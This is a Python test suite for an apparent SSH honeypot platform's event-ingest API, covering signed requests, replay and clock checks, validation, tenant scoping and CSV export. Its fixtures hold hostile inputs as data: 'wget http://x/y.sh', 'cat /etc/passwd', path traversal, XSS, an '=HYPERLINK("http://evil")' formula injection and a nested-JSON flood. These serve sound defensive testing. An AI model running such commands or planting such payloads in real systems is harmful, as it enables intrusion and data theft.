from __future__ import annotations

import asyncio
import csv
import io
import secrets
import time
from datetime import UTC, datetime, timedelta

from pydantic_core import from_json, to_json

from app import pipeline
from app.db import get_sessionmaker
from app.security import sign_payload


class SensorClient:
    """Signs requests exactly like the real sensor does."""

    def __init__(self, http, api_key: str):
        assert api_key.startswith("hnk_")
        _, key_id, secret = api_key.split("_", 2)
        self.http, self.key_id, self.secret = http, key_id, secret.encode()

    def headers(self, body: bytes, *, ts: int | None = None, nonce: str | None = None):
        ts_s = str(ts if ts is not None else int(time.time()))
        nonce = nonce or secrets.token_urlsafe(16)
        return {
            "content-type": "application/json",
            "x-hn-key-id": self.key_id,
            "x-hn-timestamp": ts_s,
            "x-hn-nonce": nonce,
            "x-hn-signature": sign_payload(self.secret, ts_s, nonce, body),
        }

    async def send(self, events, *, path="/api/v1/ingest/events", **kw):
        body = to_json({"sensor_version": "test-1", "events": events})
        return await self.http.post(path, content=body, headers=self.headers(body, **kw))


async def make_sensor(acct, name="edge", type_="ssh"):
    r = await acct.client.post("/api/v1/sensors", json={"name": name, "type": type_})
    assert r.status_code == 201, r.text
    return r.json()


def ev(**kw):
    base = {
        "event_type": "ssh.login_failed",
        "src_ip": "203.0.113.7",
        "src_port": 51515,
        "dst_port": 22,
        "username": "root",
        "password": "123456",
        "session_id": "s1",
    }
    base.update(kw)
    return base


async def test_ingest_happy_path(client, alice, captured):
    s = await make_sensor(alice)
    sc = SensorClient(client, s["api_key"])
    r = await sc.send([ev(), ev(event_type="ssh.command", command="uname -a")])
    assert r.status_code == 202, r.text
    assert r.json() == {"accepted": 2}
    assert len(captured) == 1 and len(captured[0]) == 2

    sensor = (await alice.client.get(f"/api/v1/sensors/{s['sensor']['id']}")).json()
    assert sensor["status"] == "online"
    assert sensor["event_count"] == 2
    assert sensor["sensor_version"] == "test-1"
    events = (await alice.client.get("/api/v1/events")).json()["items"]
    assert {e["event_type"] for e in events} == {"ssh.login_failed", "ssh.command"}
    assert all(e["sensor_id"] == s["sensor"]["id"] for e in events)


async def test_heartbeat_marks_online(client, alice):
    s = await make_sensor(alice)
    sc = SensorClient(client, s["api_key"])
    body = to_json({"sensor_version": "1.0"})
    r = await client.post("/api/v1/ingest/heartbeat", content=body, headers=sc.headers(body))
    assert r.status_code == 202
    sensor = (await alice.client.get(f"/api/v1/sensors/{s['sensor']['id']}")).json()
    assert sensor["status"] == "online"


async def test_bad_signature_and_unknown_key(client, alice, captured):
    s = await make_sensor(alice)
    sc = SensorClient(client, s["api_key"])
    body = to_json({"events": [ev()]})
    h = sc.headers(body)
    h["x-hn-signature"] = "0" * 64
    assert (await client.post("/api/v1/ingest/events", content=body, headers=h)).status_code == 401
    # body tampered after signing
    h = sc.headers(body)
    tampered = body.replace(b"root", b"toor")
    r = await client.post("/api/v1/ingest/events", content=tampered, headers=h)
    assert r.status_code == 401
    # wrong secret for a real key id
    forged = SensorClient(client, f"hnk_{sc.key_id}_{'a' * 64}")
    assert (await forged.send([ev()])).status_code == 401
    # missing headers
    r = await client.post(
        "/api/v1/ingest/events", content=body, headers={"content-type": "application/json"}
    )
    assert r.status_code == 401
    assert captured == []


async def test_rotated_key_rejected(client, alice):
    s = await make_sensor(alice)
    old = SensorClient(client, s["api_key"])
    rot = (await alice.client.post(f"/api/v1/sensors/{s['sensor']['id']}/rotate-key")).json()
    assert (await old.send([ev()])).status_code == 401
    assert (await SensorClient(client, rot["api_key"]).send([ev()])).status_code == 202


async def test_deleted_sensor_rejected(client, alice):
    s = await make_sensor(alice)
    sc = SensorClient(client, s["api_key"])
    await alice.client.delete(f"/api/v1/sensors/{s['sensor']['id']}")
    assert (await sc.send([ev()])).status_code == 401


async def test_replay_and_clock_skew(client, alice, captured):
    s = await make_sensor(alice)
    sc = SensorClient(client, s["api_key"])
    body = to_json({"events": [ev()]})
    h = sc.headers(body, nonce="fixed-nonce-123456")
    assert (await client.post("/api/v1/ingest/events", content=body, headers=h)).status_code == 202
    assert (await client.post("/api/v1/ingest/events", content=body, headers=h)).status_code == 409
    stale = sc.headers(body, ts=int(time.time()) - 3600)
    r = await client.post("/api/v1/ingest/events", content=body, headers=stale)
    assert r.status_code == 401


async def test_schema_validation(client, alice):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    assert (await sc.send([ev(event_type="evil.type")])).status_code == 422
    assert (await sc.send([ev(src_ip="not-an-ip")])).status_code == 422
    assert (await sc.send([ev(src_port=70000)])).status_code == 422
    assert (await sc.send([ev(session_id="../../etc")])).status_code == 422
    assert (await sc.send([{**ev(), "org_id": "someone-else"}])).status_code == 422
    assert (await sc.send([ev()] * 501)).status_code == 422
    body = b"not json"
    r = await client.post("/api/v1/ingest/events", content=body, headers=sc.headers(body))
    assert r.status_code == 400


async def test_attacker_strings_are_normalised(client, alice, captured):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    nasty = "a\x00b" + "x" * 5000
    r = await sc.send(
        [
            ev(
                username=nasty,
                command="<script>alert(1)</script>" * 500,
                event_type="ssh.command",
                data={"k": "v\x00", "deep": [[[[[[[1]]]]]]]},
            )
        ]
    )
    assert r.status_code == 202, r.text
    e = (await alice.client.get("/api/v1/events")).json()["items"][0]
    assert e["username"].startswith("a\\x00b") and len(e["username"]) == 128
    assert len(e["command"]) == 4096
    assert "\x00" not in e["data"]["k"]


async def test_hostile_json_numbers_and_nesting(client, alice, captured):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    body = (
        b'{"events": [{"event_type": "ssh.command", "src_ip": "203.0.113.7",'
        b' "data": {"nan": NaN, "inf": 1e999}}]}'
    )
    r = await client.post("/api/v1/ingest/events", content=body, headers=sc.headers(body))
    assert r.status_code == 202, r.text
    e = (await alice.client.get("/api/v1/events")).json()["items"][0]
    assert e["data"] == {"nan": "nan", "inf": "inf"}
    deep = b"[" * 200_000
    r = await client.post("/api/v1/ingest/events", content=deep, headers=sc.headers(deep))
    assert r.status_code == 400


async def test_sensor_clock_is_clamped(client, alice):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    future = (datetime.now(UTC) + timedelta(days=30)).isoformat()
    past = (datetime.now(UTC) - timedelta(minutes=5)).isoformat()
    assert (await sc.send([ev(ts=future), ev(ts=past, session_id="s2")])).status_code == 202
    items = (await alice.client.get("/api/v1/events")).json()["items"]
    ts = {i["session_id"]: datetime.fromisoformat(i["ts"]) for i in items}
    now = datetime.now(UTC)
    assert ts["s1"] <= now + timedelta(seconds=5)  # clamped to receive time
    assert now - timedelta(minutes=6) < ts["s2"] < now - timedelta(minutes=4)


async def test_ingest_rate_limit(client, alice, settings, monkeypatch):
    monkeypatch.setattr(settings, "ingest_rate_per_minute", 5)
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    assert (await sc.send([ev()] * 5)).status_code == 202
    assert (await sc.send([ev()])).status_code == 429


async def test_oversized_body_rejected(client, alice, settings):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    body = b'{"events": [], "pad": "' + b"x" * settings.ingest_max_body_bytes + b'"}'
    r = await client.post("/api/v1/ingest/events", content=body, headers=sc.headers(body))
    assert r.status_code == 413


async def test_pipeline_publishes_to_own_org_channel_only(client, alice, bob, redis, captured):
    sa = SensorClient(client, (await make_sensor(alice))["api_key"])
    await make_sensor(bob)
    ps_a, ps_b = redis.pubsub(), redis.pubsub()
    await ps_a.subscribe(pipeline.feed_channel(alice.org_id))
    await ps_b.subscribe(pipeline.feed_channel(bob.org_id))
    await sa.send([ev(command="id", event_type="ssh.command")])
    async with get_sessionmaker()() as session:
        n = await pipeline.process_events(session, redis, captured[0])
    assert n == 1

    async def next_msg(ps):
        for _ in range(20):
            m = await ps.get_message(ignore_subscribe_messages=True, timeout=0.1)
            if m:
                return m
            await asyncio.sleep(0.01)
        return None

    msg = await next_msg(ps_a)
    assert msg is not None
    payload = from_json(msg["data"])
    assert payload["kind"] == "event" and payload["command"] == "id"
    assert payload["sensor_name"] == "edge"
    assert await next_msg(ps_b) is None


async def test_events_are_tenant_scoped(client, alice, bob, captured):
    sa = SensorClient(client, (await make_sensor(alice))["api_key"])
    await sa.send([ev(session_id="alice-session")])
    assert (await bob.client.get("/api/v1/events")).json()["items"] == []
    r = await bob.client.get("/api/v1/sessions/alice-session")
    assert r.status_code == 404
    stats = (await bob.client.get("/api/v1/stats/overview")).json()
    assert stats["total_events"] == 0
    r = await bob.client.get("/api/v1/events/export.csv")
    assert r.text.strip().count("\n") == 0  # header only


async def test_filters_session_replay_and_stats(client, alice, captured):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    await sc.send(
        [
            ev(event_type="ssh.login_failed", username="admin", password="admin"),
            ev(event_type="ssh.login_success", username="root", password="toor"),
            ev(event_type="ssh.command", command="cat /etc/passwd"),
            ev(
                event_type="ssh.command",
                command="wget http://x/y.sh",
                src_ip="198.51.100.9",
                session_id="s9",
            ),
        ]
    )
    r = (await alice.client.get("/api/v1/events", params={"event_type": "ssh.command"})).json()
    assert len(r["items"]) == 2
    r = (await alice.client.get("/api/v1/events", params={"event_type": "ssh.*"})).json()
    assert len(r["items"]) == 4
    r = (await alice.client.get("/api/v1/events", params={"q": "passwd"})).json()
    assert [e["command"] for e in r["items"]] == ["cat /etc/passwd"]
    r = (await alice.client.get("/api/v1/events", params={"q": "%"})).json()
    assert r["items"] == []  # LIKE wildcards are escaped
    r = (await alice.client.get("/api/v1/events", params={"limit": 3})).json()
    assert len(r["items"]) == 3 and r["next_cursor"]
    r2 = (
        await alice.client.get("/api/v1/events", params={"limit": 3, "before_id": r["next_cursor"]})
    ).json()
    assert len(r2["items"]) == 1

    replay = (await alice.client.get("/api/v1/sessions/s1")).json()
    assert [e["event_type"] for e in replay["events"]] == [
        "ssh.login_failed",
        "ssh.login_success",
        "ssh.command",
    ]
    assert replay["username"] == "root"

    stats = (await alice.client.get("/api/v1/stats/overview", params={"hours": 6})).json()
    assert stats["total_events"] == 4
    assert stats["unique_ips"] == 2
    assert stats["login_attempts"] == 2
    assert {t["value"] for t in stats["top_commands"]} == {"cat /etc/passwd", "wget http://x/y.sh"}
    assert sum(b["count"] for b in stats["timeseries"]) == 4


async def test_csv_export_neutralises_formulas(client, alice, captured):
    sc = SensorClient(client, (await make_sensor(alice))["api_key"])
    await sc.send(
        [ev(username='=HYPERLINK("http://evil")', password="+1", event_type="ssh.login_failed")]
    )
    r = await alice.client.get("/api/v1/events/export.csv")
    assert r.status_code == 200
    assert r.headers["content-type"].startswith("text/csv")
    rows = list(csv.DictReader(io.StringIO(r.text)))
    assert rows[0]["username"].startswith("'=")
    assert rows[0]["password"] == "'+1"
